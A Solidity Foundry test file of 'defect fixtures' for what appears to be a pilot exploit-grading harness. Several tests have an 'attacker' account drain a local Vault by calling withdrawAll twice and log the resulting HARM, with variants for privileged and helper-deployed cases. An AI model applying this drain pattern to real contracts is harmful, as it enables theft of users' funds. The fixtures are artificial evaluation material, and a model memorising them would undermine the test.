// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;
import "./Base.sol"; import "./Defaults.sol";
import "../../src/Vault.sol";
/// Pilot-2 defect fixtures (pilot2/RESULT.md): test-contract views and plain ETH sends, defaults through a helper,
/// and a test-contract state change that must stay privileged.
contract Fix3 is TBase, Defaults {
    Vault v; address attacker; address alice;
    function setUp() public { v = new Vault(30); attacker = mk("attacker", 1); alice = mk("alice", 2); vm.deal(attacker, 10 ether); vm.deal(alice, 10 ether); vm.deal(address(this), 1 ether); }
    function _seed(Vault x) internal { vm.prank(alice); x.deposit{value: 5 ether}(); vm.prank(attacker); x.deposit{value: 1 ether}(); }
    function _harm(Vault x) internal view returns (uint256) { uint256 b = address(x).balance; return b >= 5 ether + 1 ? 0 : 5 ether + 1 - b; }
    // the test contract funds the vault with plain ETH and reads a view, then the attacker drains
    function test_fund_drain() public { _seed(v); (bool ok,) = address(v).call{value: 1}(""); require(ok); v.fee();
        vm.startPrank(attacker); v.withdrawAll(); v.withdrawAll(); vm.stopPrank(); emit log_named_uint("HARM", _harm(v)); }
    function test_fund_control() public { _seed(v); (bool ok,) = address(v).call{value: 1}(""); require(ok); v.fee();
        vm.startPrank(attacker); v.withdrawAll(); vm.stopPrank(); emit log_named_uint("HARM", _harm(v)); }
    // defaults reached only through a helper
    function _defaultsAttack() internal returns (Vault d) { d = _deployDefaults(); _seed(d); (bool ok,) = address(d).call{value: 1}(""); require(ok);
        vm.startPrank(attacker); d.withdrawAll(); d.withdrawAll(); vm.stopPrank(); }
    function test_fund_defaults() public { Vault d = _defaultsAttack(); emit log_named_uint("VALUE", 6 ether); emit log_named_uint("HARM", _harm(d)); }
    // the test contract itself deposits (a state change, not exempt): still privileged
    function test_selfdeposit_drain() public { _seed(v); v.deposit{value: 1}();
        vm.startPrank(attacker); v.withdrawAll(); v.withdrawAll(); vm.stopPrank(); emit log_named_uint("HARM", _harm(v)); }
}
